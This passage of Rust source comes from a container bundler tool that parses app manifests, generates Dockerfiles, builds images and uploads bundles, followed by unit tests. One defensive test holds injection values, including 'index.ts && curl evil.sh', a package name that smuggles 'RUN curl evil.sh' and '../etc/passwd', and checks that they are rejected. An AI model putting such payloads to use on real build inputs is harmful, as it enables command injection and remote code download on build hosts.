            let ypath = if yaml_yaml.exists() {
                yaml_yaml.clone()
            } else {
                yaml_yml.clone()
            };
            println!(
                "\x1b[34mReading configuration from: {}...\x1b[0m",
                ypath.display()
            );
            let content = fs::read_to_string(&ypath)
                .map_err(|e| format!("Error reading {}: {}", ypath.display(), e))?;
            let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str(&content)
                .map_err(|e| format!("Error parsing {}: {}", ypath.display(), e))?;

            let dir_name = target_dir
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| "unknown".to_string());
            let name = parsed
                .get("name")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string())
                .or_else(|| {
                    parsed
                        .get("id")
                        .and_then(|v| v.as_str())
                        .map(|s| s.to_string())
                })
                .unwrap_or(dir_name);
            let version = parsed
                .get("version")
                .and_then(|v| v.as_str())
                .unwrap_or("1.0.0")
                .to_string();

            let cfg = parse_container_config_from_manifest(&parsed, &ypath.display().to_string())?;
            let container_val = aether_common::system::manifest::container_section(&parsed);
            let sc = aether_common::system::manifest::extract_static_config(&container_val);
            let iso = container_val
                .get("isolation")
                .and_then(|v| v.as_str())
                .map(|s| s.trim().to_ascii_lowercase())
                .filter(|s| !s.is_empty());

            let pkg = if pkg_path.exists() {
                fs::read_to_string(&pkg_path).ok().and_then(|c| {
                    webergency_stack_core::codec::json::from_str::<PackageJson>(&c).ok()
                })
            } else {
                None
            };

            (name, version, Some(cfg), pkg, sc, iso)
        } else if pkg_path.exists() {
            println!(
                "\x1b[34mReading configuration from: {}...\x1b[0m",
                pkg_path.display()
            );
            let content = fs::read_to_string(&pkg_path)
                .map_err(|e| format!("Error reading package.json: {}", e))?;
            let pkg_val: ConfigValue = webergency_stack_core::codec::json::from_str(&content)
                .map_err(|e| format!("Error parsing package.json: {}", e))?;
            let sc = pkg_val
                .get("container")
                .and_then(aether_common::system::manifest::extract_static_config);
            let iso = pkg_val
                .get("container")
                .and_then(|c| c.get("isolation"))
                .and_then(|v| v.as_str())
                .map(|s| s.trim().to_ascii_lowercase())
                .filter(|s| !s.is_empty());
            let pkg: PackageJson = webergency_stack_core::codec::json::from_str(&content)
                .map_err(|e| format!("Error parsing package.json: {}", e))?;
            let dir_name = target_dir
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| "unknown".to_string());
            let name = pkg.name.clone().unwrap_or(dir_name);
            let version = pkg.version.clone().unwrap_or_else(|| "1.0.0".to_string());
            let container = pkg.container.clone();
            (name, version, container, Some(pkg), sc, iso)
        } else {
            return Err(format!(
                "Neither aether.yaml nor package.json found in \"{}\"",
                target_dir.display()
            ));
        };

    let is_bun = target_dir.join("bun.lockb").exists() || target_dir.join("bun.lock").exists();
    let runtime = container_cfg.as_ref().and_then(|c| c.runtime.clone());

    let runtime_str = if let Some(rt) = runtime {
        println!("\x1b[33mRuntime specified:\x1b[0m {}", rt.to_uppercase());
        rt
    } else {
        let detected = if is_bun {
            "bun".to_string()
        } else if target_dir.join("deno.json").exists()
            || target_dir.join("import_map.json").exists()
        {
            "deno".to_string()
        } else {
            "node".to_string()
        };

        println!(
            "\x1b[33mAuto-detected runtime:\x1b[0m {}",
            detected.to_uppercase()
        );
        detected
    };
    let main_file = pkg_opt
        .as_ref()
        .and_then(|p| p.main.clone())
        .unwrap_or_else(|| "index.js".to_string());

    let pkg_name = project_name.clone();
    let pkg_version = project_version.clone();
    let build_dir = container_cfg
        .as_ref()
        .and_then(|c| c.web_build_dir.clone())
        .unwrap_or_else(|| "dist".to_string());
    let has_build_script = pkg_opt
        .as_ref()
        .and_then(|p| p.scripts.as_ref())
        .map(|s| s.contains_key("build"))
        .unwrap_or(false);

    let is_pure_static = static_config
        .as_ref()
        .map(|s| s.mode == "static")
        .unwrap_or(false);
    let static_release_version = version_from_source_spec(source)
        .or_else(|| {
            let v = project_version.trim().strip_prefix('v').unwrap_or(project_version.trim());
            if !v.is_empty() && aether_common::system::validate_safe_identifier(v).is_ok() {
                Some(v.to_string())
            } else {
                None
            }
        })
        .unwrap_or_else(|| "1.0.0".to_string());

    let default_npm = aether_common::system::NpmConfig::default();
    let npm_cfg = aether_config
        .as_ref()
        .map(|c| &c.npm)
        .unwrap_or(&default_npm);
    let env_npm_token = if rt_opts.use_env_npm_token {
        env::var("NPM_TOKEN").ok()
    } else {
        None
    };
    let npmrc_content = build_npmrc_content(npm_cfg, env_npm_token.as_deref());
    let use_npmrc_secret = npmrc_content.is_some();

    let (default_command, dockerfile_content) = build_dockerfile_and_default_command(
        &runtime_str,
        &pkg_name,
        &pkg_version,
        &main_file,
        &build_dir,
        has_build_script,
        is_bun,
        use_npmrc_secret,
    )?;

    let allowed_domains = container_cfg
        .as_ref()
        .and_then(|c| c.allowed_domains.clone().or_else(|| c.domains.clone()))
        .unwrap_or_default();

    let allowed_ips = container_cfg
        .as_ref()
        .and_then(|c| c.allowed_ips.clone().or_else(|| c.ips.clone()))
        .unwrap_or_default();

    let ports = container_cfg
        .as_ref()
        .and_then(|c| c.ports.clone())
        .unwrap_or_default();

    let vpn = container_cfg.as_ref().and_then(|c| {
        c.vpn.as_ref().map(|v| {
            let interface = v.interface.clone().unwrap_or_else(|| "wg0".to_string());
            let allowed_ips = v
                .allowed_ips
                .clone()
                .or_else(|| v.ips.clone())
                .unwrap_or_default();
            VpnSandboxConfig {
                interface,
                allowed_ips,
            }
        })
    });

    let image = if let Some(ref img) = image_name_override {
        img.clone()
    } else {
        container_cfg
            .as_ref()
            .and_then(|c| c.image.clone())
            .unwrap_or_else(|| format!("aether-{}:latest", project_name))
    };

    let command_val = container_cfg
        .as_ref()
        .and_then(|c| c.command.clone().or_else(|| c.entrypoint.clone()));

    let command = match command_val {
        Some(ConfigValue::Array(arr)) => arr
            .iter()
            .map(|v| v.as_str().unwrap_or("").to_string())
            .collect(),
        Some(ConfigValue::String(s)) => s.split_whitespace().map(|part| part.to_string()).collect(),
        _ => default_command,
    };

    let mut instance_name = name_override.unwrap_or_else(|| project_name.clone());
    instance_name = instance_name.replace('/', "-");

    let instance_id = id_override.unwrap_or_else(aether_common::system::generate_instance_id);
    aether_common::system::validate_safe_identifier(&instance_id)?;

    let instances_dir = if let Some(ref path) = instances_path_override {
        path.join(&instance_id)
    } else {
        match find_instances_dir() {
            Some(dir) => dir.join(&instance_id),
            None => {
                let mut d = target_dir.clone();
                d.pop();
                d.pop();
                d.push("instances");
                d.push(&instance_id);
                d
            }
        }
    };

    println!(
        "\x1b[34mOutput instance folder: {}...\x1b[0m",
        instances_dir.display()
    );

    let _ = fs::create_dir_all(&instances_dir);

    let storage_dir = instances_dir.join("storage");
    let _ = fs::create_dir_all(&storage_dir);

    let dest_env_enc = instances_dir.join(".env.enc");
    if !dest_env_enc.exists() {
        let src_template = target_dir.join(".env.template");
        let src_example = target_dir.join(".env.example");
        let raw_content = if src_example.exists() {
            println!(
                "\x1b[32mPopulating encrypted secrets from example: {}...\x1b[0m",
                src_example.display()
            );
            fs::read_to_string(&src_example).unwrap_or_default()
        } else if src_template.exists() {
            println!(
                "\x1b[32mPopulating encrypted secrets from template: {}...\x1b[0m",
                src_template.display()
            );
            fs::read_to_string(&src_template).unwrap_or_default()
        } else {
            println!("\x1b[32mInitializing empty encrypted secrets file...\x1b[0m");
            String::new()
        };
        let vars = aether_common::system::crypto::parse_env_str(&raw_content);
        let _ = aether_common::system::crypto::save_env_to_dir(&instances_dir, &vars);
    }

    let dest_example = instances_dir.join(".env.example");
    let src_example = target_dir.join(".env.example");
    let src_template = target_dir.join(".env.template");
    if src_example.exists() {
        let _ = fs::copy(&src_example, &dest_example);
    } else if src_template.exists() {
        let _ = fs::copy(&src_template, &dest_example);
    }

    let dest_yaml1 = instances_dir.join("aether.yaml");
    let src_yaml1 = target_dir.join("aether.yaml");
    if src_yaml1.exists() {
        let _ = fs::copy(&src_yaml1, &dest_yaml1);
    }
    let dest_yaml2 = instances_dir.join("aether.yml");
    let src_yaml2 = target_dir.join("aether.yml");
    if src_yaml2.exists() {
        let _ = fs::copy(&src_yaml2, &dest_yaml2);
    }

    let dest_pkg = instances_dir.join("package.json");
    let src_pkg = target_dir.join("package.json");
    if src_pkg.exists() {
        let _ = fs::copy(&src_pkg, &dest_pkg);
    }

    let dest_aether_docker = instances_dir.join("aether.docker");
    let src_aether_docker = target_dir.join("aether.docker");
    if src_aether_docker.exists() {
        let _ = fs::copy(&src_aether_docker, &dest_aether_docker);
    }

    let dockerfile_path = resolve_dockerfile_path(&target_dir);
    let using_aether_docker = dockerfile_path
        .file_name()
        .and_then(|n| n.to_str())
        .map(|n| n == "aether.docker")
        .unwrap_or(false);

    if !no_build && !is_pure_static {
        if using_aether_docker {
            println!("\x1b[90mUsing package aether.docker (custom image definition).\x1b[0m");
        } else if dockerfile_path.exists() && !overwrite {
            println!(
                "\x1b[90mDockerfile already exists. Skipping creation. Use --overwrite to replace.\x1b[0m"
            );
        } else {
            println!("\x1b[32mGenerating Dockerfile...\x1b[0m");

            if fs::write(&dockerfile_path, dockerfile_content).is_err() {
                return Err("Error writing Dockerfile".to_string());
            }
        }
    }

    // Locate and update the main instances.json file directly
    let registry_path = if let Some(parent) = instances_dir.parent() {
        if let Some(grandparent) = parent.parent() {
            grandparent.join("instances.json")
        } else {
            parent.join("instances.json")
        }
    } else {
        instances_dir.join("instances.json")
    };

    let mut registry: ConfigValue = if registry_path.exists() {
        match fs::read_to_string(&registry_path) {
            Ok(content) => webergency_stack_core::codec::json::from_str(&content)
                .unwrap_or_else(|_| webergency_stack_core::json!({})),
            Err(_) => webergency_stack_core::json!({}),
        }
    } else {
        webergency_stack_core::json!({})
    };

    if !registry.is_object() {
        registry = webergency_stack_core::json!({});
    }

    let existing_sandbox_id = registry
        .get(&instance_id)
        .and_then(|entry| entry.get("sandbox"))
        .and_then(|sb| sb.get("id"))
        .and_then(|id| id.as_u64())
        .unwrap_or(0);

    let sandbox_json = webergency_stack_core::json!({
        "id": existing_sandbox_id,
        "command": command,
        "allowedDomains": allowed_domains,
        "allowedIPs": allowed_ips,
        "ports": ports,
        "vpn": vpn,
        "staticConfig": static_config,
        "isolation": manifest_isolation,
    });

    if let Some(entry) = registry.get_mut(&instance_id) {
        merge_sandbox_entry(entry, sandbox_json);
    } else {
        let new_entry = webergency_stack_core::json!({
            "name": instance_name,
            "package": project_name,
            "version": static_release_version,
            "enabled": true,
            "events": {
                "created": webergency_stack_core::rt::time::UtcDateTime::now().to_rfc3339(),
                "updated": webergency_stack_core::rt::time::UtcDateTime::now().to_rfc3339(),
            },
            "sandbox": sandbox_json,
        });
        registry
            .as_object_mut()
            .unwrap()
            .insert(instance_id.clone(), new_entry);
    }

    let registry_content = webergency_stack_core::codec::json::to_string_pretty(&registry);
    write_file_atomic(&registry_path, registry_content.as_bytes()).map_err(|e| {
        format!(
            "Failed to atomically write instance registry {:?}: {}",
            registry_path, e
        )
    })?;

    let mut build_tool = String::new();

    if is_pure_static {
        let sc = static_config.as_ref().unwrap();
        let any_missing = sc.routes.iter().any(|r| !target_dir.join(&r.dir).is_dir());

        if any_missing && has_build_script && !no_build {
            build_tool = detect_container_build_tool();
            if build_tool.is_empty() {
                return Err(
                    "Static build output directory is missing and neither podman nor docker is available to run the build script."
                        .to_string(),
                );
            }
            let builder_image = if is_bun {
                "oven/bun:alpine"
            } else {
                "node:alpine"
            };
            let build_script = if is_bun {
                "bun install && bun run build"
            } else {
                "npm install && npm run build"
            };
            let builder_name = format!(
                "aether-static-builder-{}-{}",
                std::process::id(),
                next_bundler_tmp_seq()
            );
            let _npmrc_guard = if let Some(ref content) = npmrc_content {
                Some(write_temp_npmrc(content)?)
            } else {
                None
            };
            let npmrc_host_path = _npmrc_guard.as_ref().map(|g| g.0.as_path());
            let builder_args = build_static_builder_args(
                &builder_name,
                &target_dir,
                builder_image,
                build_script,
                npmrc_host_path,
            );
            println!(
                "\x1b[34mBuilding static assets in throwaway {} container...\x1b[0m",
                builder_image
            );
            let mut build_cmd = Command::new(&build_tool);
            build_cmd.args(&builder_args);
            let tool_for_kill = build_tool.clone();
            let name_for_kill = builder_name.clone();
            let (exit_code, timed_out, _dur, stdout, stderr, _trunc) =
                aether_common::system::tasks::run_command_with_timeout_and_capture(
                    build_cmd,
                    STATIC_BUILDER_TIMEOUT,
                    256 * 1024,
                    None,
                    None,
                    move || {
                        let _ = Command::new(&tool_for_kill)
                            .args(["rm", "-f", &name_for_kill])
                            .stdout(Stdio::null())
                            .stderr(Stdio::null())
                            .status();
                    },
                )
                .map_err(|e| format!("Failed to run static builder container: {}", e))?;
            print!("{}", stdout);
            eprint!("{}", stderr);
            if timed_out {
                return Err(format!(
                    "Static asset build timed out after {}s inside builder container",
                    STATIC_BUILDER_TIMEOUT.as_secs()
                ));
            }
            if exit_code != 0 {
                return Err("Static asset build failed inside builder container".to_string());
            }
        }

        let staged_path = aether_common::system::static_assets::stage_static_release_from_dir_in_dir(
            &instances_dir,
            &static_release_version,
            &sc.routes,
            &target_dir,
        )?;
        println!(
            "\x1b[32mStaged pure static release v{} at {}\x1b[0m",
            static_release_version,
            staged_path.display()
        );
        if !aether_common::system::static_assets::static_link_path_in_dir(&instances_dir).exists() {
            aether_common::system::static_assets::activate_static_release_in_dir(
                &instances_dir,
                &static_release_version,
            )?;
            println!(
                "\x1b[32;1mActivated static release v{} (no container image built).\x1b[0m",
                static_release_version
            );
        }
    } else {
        println!("\x1b[34mBuilding container image: {}...\x1b[0m", image);

        if !no_build {
            build_tool = detect_container_build_tool();
        }

        if build_tool.is_empty() {
            if no_build {
                println!(
                    "\x1b[33mBypassing local container image compilation (--no-build active).\x1b[0m"
                );
            } else {
                println!(
                    "\x1b[33mWarning: Neither podman nor docker commands could be located on host machine.\x1b[0m"
                );
                println!("Please build the container manually using:");
                println!(
                    "  podman build -f {} -t {} {}",
                    dockerfile_path.display(),
                    image,
                    target_dir.display()
                );
            }
        } else {
            let mut build_cmd = Command::new(&build_tool);
            build_cmd.arg("build");

            if build_tool == "podman" {
                build_cmd.arg("--pull=newer");
            } else if build_tool == "docker" {
                build_cmd.arg("--pull");
            }

            let _npmrc_guard = if let Some(ref content) = npmrc_content {
                let guard = write_temp_npmrc(content)?;
                if build_tool == "docker" {
                    build_cmd.env("DOCKER_BUILDKIT", "1");
                }
                build_cmd
                    .arg("--secret")
                    .arg(format!("id=npmrc,src={}", guard.0.display()));
                Some(guard)
            } else {
                None
            };

            build_cmd
                .arg("-f")
                .arg(&dockerfile_path)
                .arg("-t")
                .arg(&image)
                .arg(".")
                .current_dir(&target_dir);

            let pull_flag = if build_tool == "podman" {
                "--pull=newer "
            } else {
                "--pull "
            };
            let secret_flag = if _npmrc_guard.is_some() {
                "--secret id=npmrc,src=<ephemeral> "
            } else {
                ""
            };
            println!(
                "Executing: \x1b[90m{} build {}{}-f \"{}\" -t {} .\x1b[0m in {}",
                build_tool,
                pull_flag,
                secret_flag,
                dockerfile_path.display(),
                image,
                target_dir.display()
            );

            build_cmd.stdout(Stdio::piped());
            build_cmd.stderr(Stdio::piped());

            let output = build_cmd.output();
            let log_path = target_dir.join("build.log");

            match output {
                Ok(out) => {
                    let stdout_str = String::from_utf8_lossy(&out.stdout).to_string();
                    let stderr_str = String::from_utf8_lossy(&out.stderr).to_string();

                    let combined = format!(
                        "=== STDOUT ===\n{}\n=== STDERR ===\n{}\n",
                        stdout_str, stderr_str
                    );
                    let _ = fs::write(&log_path, combined);

                    print!("{}", stdout_str);
                    eprint!("{}", stderr_str);

                    if !out.status.success() {
                        return Err("Error building container image".to_string());
                    }
                }
                Err(err) => {
                    let _ = fs::write(
                        &log_path,
                        format!("Failed to execute build command: {}", err),
                    );
                    return Err(format!("Failed to execute build command: {}", err));
                }
            }

            println!("\x1b[32;1mSuccessfully bundled Aether pod container image!\x1b[0m");
            println!(
                "To run the pod using the daemon sandbox, register and execute via the state panel."
            );
        }

        // Hybrid mode: stage static routes from project dir (if present) or extract from built image
        if let Some(ref sc) = static_config
            && !sc.routes.is_empty()
        {
            let all_present_locally = sc.routes.iter().all(|r| target_dir.join(&r.dir).is_dir());
            let staged_res = if all_present_locally {
                Some(
                    aether_common::system::static_assets::stage_static_release_from_dir_in_dir(
                        &instances_dir,
                        &static_release_version,
                        &sc.routes,
                        &target_dir,
                    ),
                )
            } else if !no_build && !build_tool.is_empty() {
                Some(
                    aether_common::system::static_assets::stage_static_release_from_image_in_dir(
                        &instances_dir,
                        &static_release_version,
                        &sc.routes,
                        &build_tool,
                        &image,
                        "/app",
                    ),
                )
            } else {
                None
            };

            if let Some(res) = staged_res {
                let staged_path = res?;
                println!(
                    "\x1b[32mStaged hybrid static assets v{} at {}\x1b[0m",
                    static_release_version,
                    staged_path.display()
                );
                if !aether_common::system::static_assets::static_link_path_in_dir(&instances_dir)
                    .exists()
                {
                    aether_common::system::static_assets::activate_static_release_in_dir(
                        &instances_dir,
                        &static_release_version,
                    )?;
                }
            }
        }
    }

    if let Some((target_name, target)) = resolved_upload_target {
        if export_image {
            if build_tool.is_empty() {
                return Err(
                    "Cannot export image because neither podman nor docker is installed."
                        .to_string(),
                );
            }

            println!("Exporting container image {} to tarball...", image);
            let image_tar_path = instances_dir.join("image.tar");

            let save_status = Command::new(&build_tool)
                .arg("save")
                .arg("-o")
                .arg(&image_tar_path)
                .arg(&image)
                .status();

            if save_status.map(|s| !s.success()).unwrap_or(true) {
                return Err("Failed to export container image".to_string());
            }
        }

        let bundle_filename = format!("{}-pod.tar.gz", instance_id);
        let bundle_path = std::env::temp_dir().join(format!(
            ".aether-upload-{}-{}",
            std::process::id(),
            bundle_filename
        ));

        println!("Creating bundle archive: {}...", bundle_filename);
        let archive_res = create_pod_bundle_tar_gz(&instance_id, &instances_dir, &bundle_path);

        if export_image {
            let _ = fs::remove_file(instances_dir.join("image.tar"));
        }

        archive_res?;

        let upload_res = match target {
            StorageTarget::Http(ref http) => {
                println!("Uploading bundle via HTTP to {}...", http.url);
                upload_bundle_http(http, &bundle_path, tls_cfg)
            }
            StorageTarget::S3(ref s3) => {
                println!("Uploading bundle via S3 to bucket: {}...", s3.bucket);
                upload_bundle_s3(s3, &bundle_filename, &bundle_path, tls_cfg)
            }
            StorageTarget::Sftp(_) => Err(sftp_retirement_error(&target_name)),
        };

        let _ = fs::remove_file(&bundle_path);
        upload_res?;

        println!("\x1b[32;1mBundle upload completed successfully!\x1b[0m");
    }

    Ok(())
}

fn main() {
    let args: Vec<String> = env::args().collect();

    if args
        .iter()
        .any(|a| a == "-v" || a == "--version" || a == "version")
    {
        println!("aether-bundler {}", env!("CARGO_PKG_VERSION"));
        return;
    }

    if args.iter().any(|a| a == "-h" || a == "--help")
        || args.get(1).map(|s| s.as_str()) == Some("help")
    {
        let app = build_cli_app();
        if let Some(cmd) = args
            .get(2)
            .filter(|_| args.get(1).map(|s| s.as_str()) == Some("help"))
            && let Some(sub_help) = app.render_subcommand_help(cmd)
        {
            print!("{}", sub_help);
            return;
        }
        show_help();
        return;
    }

    if args.get(1).map(|s| s.as_str()) == Some("completions") {
        let app = build_cli_app();
        let parsed = app.parse_args(args.iter().skip(1));
        if let Err(e) = app.try_handle_standard_command(&parsed) {
            eprintln!("Error: {}", e);
            std::process::exit(1);
        }
        return;
    }

    let keep_tmp = args.iter().any(|a| a == "--keep-tmp");
    let mut temp_dir_to_clean = None;

    let result = run_bundler(&args, &mut temp_dir_to_clean);

    if let Err(err) = result {
        eprintln!("\x1b[31mBundler Error: {}\x1b[0m", err);

        if !keep_tmp {
            if let Some(ref path) = temp_dir_to_clean {
                println!("Cleaning up temporary build folder: {}...", path.display());
                let _ = fs::remove_dir_all(path);
            }
        } else if let Some(ref path) = temp_dir_to_clean {
            println!(
                "\x1b[33mWarning: Kept temporary build folder: {}\x1b[0m",
                path.display()
            );
        }

        std::process::exit(1);
    }

    if !keep_tmp && let Some(ref path) = temp_dir_to_clean {
        println!("Cleaning up temporary build folder: {}...", path.display());
        let _ = fs::remove_dir_all(path);
    }
}

fn validate_dockerfile_relative_path(value: &str, field: &str) -> Result<(), String> {
    if value.is_empty()
        || value.starts_with('/')
        || value.starts_with('-')
        || value.contains("..")
        || value
            .chars()
            .any(|c| !(c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '/' || c == '-'))
    {
        return Err(format!(
            "Invalid {} for Dockerfile generation: '{}'",
            field, value
        ));
    }
    Ok(())
}

fn sanitize_dockerfile_env_value(value: &str, field: &str) -> Result<String, String> {
    if value.chars().any(|c| c.is_control()) {
        return Err(format!(
            "Invalid control character in {} for Dockerfile generation",
            field
        ));
    }
    Ok(value
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
        .replace('$', "\\$"))
}

fn build_dockerfile_and_default_command(
    runtime_str: &str,
    pkg_name: &str,
    pkg_version: &str,
    main_file: &str,
    build_dir: &str,
    has_build_script: bool,
    is_bun: bool,
    use_npmrc_secret: bool,
) -> Result<(Vec<String>, String), String> {
    let escaped_name = sanitize_dockerfile_env_value(pkg_name, "package name")?;
    let escaped_version = sanitize_dockerfile_env_value(pkg_version, "package version")?;
    validate_dockerfile_relative_path(main_file, "main file")?;
    validate_dockerfile_relative_path(build_dir, "webBuildDir")?;

    let env_instructions = format!(
        "ENV npm_package_name=\"{}\"\n\
         ENV npm_package_version=\"{}\"\n",
        escaped_name, escaped_version
    );

    let default_command;
    let dockerfile_content;

    if runtime_str == "web" || runtime_str == "static" {
        // Pure static sites are served directly from host disk via aether-ingress; no container image is built.
        let _ = has_build_script;
        let _ = is_bun;
        let _ = use_npmrc_secret;
        default_command = Vec::new();
        dockerfile_content = String::new();
    } else if runtime_str == "bun" {
        default_command = vec!["bun".to_string(), "run".to_string(), main_file.to_string()];
        let cmd_json = webergency_stack_core::codec::json::to_string(&default_command);
        let install_step = if use_npmrc_secret {
            "RUN --mount=type=secret,id=npmrc NPM_CONFIG_USERCONFIG=/run/secrets/npmrc bun install --production\n"
        } else {
            "RUN bun install --production\n"
        };
        dockerfile_content = format!(
            "FROM oven/bun:alpine\n\
            WORKDIR /app\n\
            {}COPY package*.json bun.lockb* ./\n\
            {}\
            COPY . .\n\
            CMD {}\n",
            env_instructions, install_step, cmd_json
        );
    } else if runtime_str == "deno" {
        let _ = use_npmrc_secret;
        default_command = vec![
            "deno".to_string(),
            "run".to_string(),
            "--allow-net".to_string(),
            main_file.to_string(),
        ];
        let cmd_json = webergency_stack_core::codec::json::to_string(&default_command);
        dockerfile_content = format!(
            "FROM denoland/deno:alpine\n\
            WORKDIR /app\n\
            {}COPY . .\n\
            RUN deno cache {}\n\
            CMD {}\n",
            env_instructions, main_file, cmd_json
        );
    } else {
        default_command = vec!["node".to_string(), ".".to_string()];
        let install_step = if use_npmrc_secret {
            "RUN --mount=type=secret,id=npmrc NPM_CONFIG_USERCONFIG=/run/secrets/npmrc npm install --omit=dev\n"
        } else {
            "RUN npm install --omit=dev\n"
        };
        dockerfile_content = format!(
            "FROM node:alpine\n\
            WORKDIR /app\n\
            {}COPY package*.json ./\n\
            {}\
            COPY . .\n\
            CMD [\"node\", \".\"]\n",
            env_instructions, install_step
        );
    }

    Ok((default_command, dockerfile_content))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{BufRead, BufReader, Read, Write};
    use std::net::TcpListener;
    use std::sync::{Arc, Mutex};
    use std::thread;
    use webergency_stack_core::net::tls::{TlsServerConfig, TlsStream};
    use webergency_stack_core::security::crypto::base64::encode as encode_base64;
    use webergency_stack_core::security::crypto::p384::P384Keypair;
    use webergency_stack_core::security::crypto::sha512::Sha512;
    use webergency_stack_core::security::crypto::x509::{
        RootCertStore, generate_self_signed_p384_cert,
    };
    use webergency_stack_core::storage::archive::ZipWriter;

    fn read_http_request_with_body<R: Read>(
        stream: &mut R,
    ) -> (String, Vec<(String, String)>, Vec<u8>) {
        let mut reader = BufReader::new(stream);
        let mut req_line = String::new();
        reader.read_line(&mut req_line).unwrap();
        let mut headers = Vec::new();
        let mut content_length = 0usize;
        loop {
            let mut line = String::new();
            let n = reader.read_line(&mut line).unwrap();
            if n == 0 || line == "\r\n" || line == "\n" {
                break;
            }
            if let Some((k, v)) = line.split_once(':') {
                let key = k.trim().to_ascii_lowercase();
                let val = v.trim().to_string();
                if key == "content-length" {
                    content_length = val.parse().unwrap_or(0);
                }
                headers.push((key, val));
            }
        }
        let mut body = vec![0u8; content_length];
        if content_length > 0 {
            reader.read_exact(&mut body).unwrap();
        }
        (req_line.trim().to_string(), headers, body)
    }

    fn build_tgz_archive(prefix: &str, entries: &[(&str, &[u8], u32)]) -> Vec<u8> {
        let mut out = Vec::new();
        {
            let gz = GzipEncoder::new(&mut out).unwrap();
            let mut tar = TarStreamWriter::new(gz);
            if !prefix.is_empty() {
                tar.append_dir(prefix, 0o755).unwrap();
            }
            for (rel, data, mode) in entries {
                let full = if prefix.is_empty() {
                    (*rel).to_string()
                } else {
                    format!("{}/{}", prefix, rel)
                };
                tar.append_file(&full, data, *mode).unwrap();
            }
            let gz = tar.finish().unwrap();
            gz.finish().unwrap();
        }
        out
    }

    fn build_zip_archive(prefix: &str, entries: &[(&str, &[u8], u32)]) -> Vec<u8> {
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut cursor);
            if !prefix.is_empty() {
                zw.add_dir(prefix, 0o755).unwrap();
            }
            for (rel, data, mode) in entries {
                let full = if prefix.is_empty() {
                    (*rel).to_string()
                } else {
                    format!("{}/{}", prefix, rel)
                };
                zw.add_file(&full, data, *mode).unwrap();
            }
            zw.finish().unwrap();
        }
        cursor.into_inner()
    }

    #[test]
    fn test_dockerfile_generation_rejects_injection_and_escapes_env() {
        assert!(
            build_dockerfile_and_default_command(
                "deno",
                "app",
                "1.0.0",
                "index.ts && curl evil.sh",
                "dist",
                false,
                false,
                false,
            )
            .is_err()
        );

        assert!(
            build_dockerfile_and_default_command(
                "web",
                "app",
                "1.0.0",
                "index.js",
                "../etc/passwd",
                true,
                false,
                false,
            )
            .is_err()
        );

        assert!(
            build_dockerfile_and_default_command(
                "node",
                "app\"\nRUN curl evil.sh",
                "1.0.0",
                "index.js",
                "dist",
                false,
                false,
                false,
            )
            .is_err()
        );

        let (cmd, dockerfile) = build_dockerfile_and_default_command(
            "bun",
            "@scope/my-app",
            "1.0.0",
            "src/index.ts",
            "dist",
            false,
            true,
            false,
        )
        .unwrap();
        assert_eq!(cmd, vec!["bun", "run", "src/index.ts"]);
        assert!(dockerfile.contains("CMD [\"bun\",\"run\",\"src/index.ts\"]"));
        assert!(dockerfile.contains("RUN bun install --production\n"));
        assert!(!dockerfile.contains("--mount=type=secret"));
    }

    #[test]
    fn test_dockerfile_generation_with_npmrc_secret() {
        let (_cmd, node_df) = build_dockerfile_and_default_command(
            "node",
            "@ramp-utils/test-aether-app-1",
            "1.0.0",
            "dist/index.js",
            "dist",
            false,
            false,
            true,
        )
        .unwrap();
        assert!(node_df.contains(
            "RUN --mount=type=secret,id=npmrc NPM_CONFIG_USERCONFIG=/run/secrets/npmrc npm install --omit=dev\n"
        ));

        let (_cmd, bun_df) = build_dockerfile_and_default_command(
            "bun",
            "@ramp-utils/test-aether-app-1",
            "1.0.0",
            "src/index.ts",
            "dist",
            false,
            true,
            true,
        )
        .unwrap();
        assert!(bun_df.contains(
            "RUN --mount=type=secret,id=npmrc NPM_CONFIG_USERCONFIG=/run/secrets/npmrc bun install --production\n"
        ));
    }

    #[test]
    fn test_parse_flat_aether_yaml() {
        let yaml = r#"
id: api-service-node
name: api-service-node
version: 2.0.0
runtime: node
image: aether-api-service-node:latest
allowedDomains:
  - "*.ramp.global"
  - "google.com"
allowedIPs:
  - "8.8.8.8"
ports:
  "8080": api.example.com
  "443": 8443
"#;
        let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str(yaml).unwrap();
        let cfg = parse_container_config_from_manifest(&parsed, "test.yaml").unwrap();
        assert_eq!(cfg.runtime.as_deref(), Some("node"));
        assert_eq!(cfg.image.as_deref(), Some("aether-api-service-node:latest"));
        let domains = cfg.allowed_domains.clone().or(cfg.domains.clone()).unwrap();
        assert!(domains.contains(&"google.com".to_string()));
        let ips = cfg.allowed_ips.clone().or(cfg.ips.clone()).unwrap();
        assert_eq!(ips, vec!["8.8.8.8".to_string()]);
        let ports = cfg.ports.unwrap();
        assert_eq!(
            ports.get("8080").map(|s| s.as_str()),
            Some("api.example.com")
        );
        assert_eq!(ports.get("443").map(|s| s.as_str()), Some("8443"));
    }

    #[test]
    fn test_parse_nested_container_yaml() {
        let yaml = r#"
name: demo
container:
  runtime: bun
  allowedDomains:
    - example.com
"#;
        let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str(yaml).unwrap();
        let cfg = parse_container_config_from_manifest(&parsed, "test.yaml").unwrap();
        assert_eq!(cfg.runtime.as_deref(), Some("bun"));
    }

    #[test]
    fn test_json_value_as_string_ports() {
        assert_eq!(
            json_value_as_string(&webergency_stack_core::json!(8080)),
            Some("8080".to_string())
        );
        assert_eq!(
            json_value_as_string(&webergency_stack_core::json!("8080")),
            Some("8080".to_string())
        );
    }

    #[test]
    fn test_pure_static_bundle_stages_without_dockerfile_or_ingress_static() {
        let root =
            std::env::temp_dir().join(format!("aether-bundler-static-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        let proj = root.join("site");
        let instances_root = root.join("instances");
        fs::create_dir_all(proj.join("dist/assets")).unwrap();
        fs::create_dir_all(&instances_root).unwrap();
        fs::write(
            proj.join("aether.yaml"),
            "name: my-site\nversion: 2.1.0\ndomain: http://site.example.com\nstatic: ./dist\nspa: true\n",
        )
        .unwrap();
        fs::write(proj.join("dist/index.html"), "<h1>Hello Static</h1>").unwrap();
